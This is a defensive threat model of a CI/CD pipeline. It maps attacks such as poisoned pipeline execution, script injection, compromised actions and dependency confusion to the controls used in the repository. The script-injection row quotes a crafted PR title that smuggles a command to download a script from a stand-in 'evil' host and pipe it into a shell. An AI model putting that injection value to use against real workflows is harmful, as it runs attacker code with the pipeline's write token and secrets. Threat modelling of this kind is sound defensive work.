# Pipeline threat model

This is a threat model of the CI/CD pipeline itself, not of the demo app. The pipeline is the asset:
it holds a token that can write to the repository, it can mint OIDC identities that clouds and
Sigstore trust, and what it builds gets signed as "official".

## Assets

| Asset | Why an attacker wants it |
|---|---|
| `GITHUB_TOKEN` | Push code, tamper with releases, approve its own changes |
| OIDC identity of a workflow | Assume cloud roles that trust it; produce signatures/attestations that verify as "this repo's release" |
| Release artifact + its signature | Ship malicious code that downstream users verify as legitimate |
| Runner | Persistence, lateral movement, stealing anything the job can read |

## Entry points and controls

| # | Attack | Example | Controls in this repo | Where |
|---|---|---|---|---|
| T1 | **Poisoned pipeline execution (PPE)**: untrusted code runs in a privileged context | `pull_request_target` workflow checks out the PR head and runs `npm install` → attacker's `postinstall` runs with write token and secrets | Only `pull_request` is used for untrusted code; custom Semgrep rule `gha-pr-target-checkout-head`; zizmor `dangerous-triggers` audit | `ci.yml`, `semgrep-rules/`, `reusable-workflow-lint.yml` |
| T2 | **Script injection** via GitHub context | PR titled `"; curl https://evil/x.sh \| sh #` interpolated by `${{ }}` into `run:` | Untrusted values only ever passed through `env:`; custom Semgrep rule `gha-untrusted-input-in-run`; zizmor `template-injection` | all workflows, `semgrep-rules/` |
| T3 | **Compromised third-party action** | A maintainer token is stolen and the `v4` tag is moved to a commit that dumps secrets (the tj-actions/changed-files incident, March 2025) | Every action pinned to a full commit SHA; custom Semgrep rule `gha-unpinned-action`; zizmor `unpinned-uses`; Dependabot updates the pins with a 7-day cooldown | all workflows, `dependabot.yml` |
| T4 | **Compromised tool download** | A scanner binary fetched with `curl` is swapped on the mirror | Release checksums pinned in the workflow and checked with `sha256sum --check`; Semgrep image pinned by digest; zizmor version pinned | `reusable-secret-scan.yml`, `reusable-workflow-lint.yml`, `reusable-sast.yml` |
| T5 | **Malicious or vulnerable dependency** | Typosquat or hijacked npm package with an install script | `npm ci` from a lockfile with integrity hashes; install scripts disabled (`.npmrc` + `--ignore-scripts`); `npm audit`; `npm audit signatures`; dependency-review on PRs; Dependabot cooldown | `.npmrc`, `reusable-sca.yml` |
| T6 | **Dependency confusion** | Attacker publishes a public package with the same name as an internal one, at a higher version | Single registry configured; private scopes would be mapped explicitly to their registry (`.npmrc` comment); lockfile pins resolved URLs | `.npmrc`, `package-lock.json` |
| T7 | **Over-privileged token** | Any compromised step can use whatever the job's token allows | `permissions: {}` at workflow level; each job asks only for what it needs; `persist-credentials: false` so the token isn't left in `.git/config` | all workflows |
| T8 | **Long-lived cloud/signing secrets** | A stored `AWS_SECRET_ACCESS_KEY` or signing key leaks from logs, forks or a compromised action | No stored secrets at all. Signing is keyless (Sigstore via OIDC); cloud access would use OIDC federation scoped by the `sub` claim, which now carries immutable owner/repo IDs (templates in `docs/oidc/`) | `release.yml`, `oidc-claims.yml` |
| T9 | **Leaked secrets in the repo** | A developer commits an API key; deleting it later doesn't remove it from history | gitleaks scans the full git history on every PR and push, with a custom rule for an org-specific token format | `reusable-secret-scan.yml`, `.gitleaks.toml` |
| T10 | **Cache poisoning** | A low-trust workflow writes a poisoned dependency cache that the release job restores | Release job uses no cache; zizmor `cache-poisoning` audit | `release.yml` |
| T11 | **Artifact tampering after build** | Artifact replaced between build and use | SLSA provenance + SBOM attestations bound to the artifact's SHA-256; keyless cosign signature; a separate read-only job verifies all three plus the checksum | `release.yml` |
| T12 | **Unexpected network egress** from the build | Compromised step exfiltrates data | harden-runner records egress in **audit** mode (not yet blocking, see limitations) | `release.yml` |

## Not covered (and why)

- **Branch protection / rulesets** (required reviews, required status checks, no force-push) are repository settings, not files. They have to be switched on in the GitHub UI; the README lists the recommended settings.
- **Self-hosted runners**: everything here runs on GitHub-hosted ephemeral runners.
- **Egress blocking**: harden-runner is in audit mode. Moving to `egress-policy: block` needs an allow-list built from several audited runs.
- **Reproducible builds**: provenance proves *where and how* the artifact was built, not that a rebuild gives the same bytes.
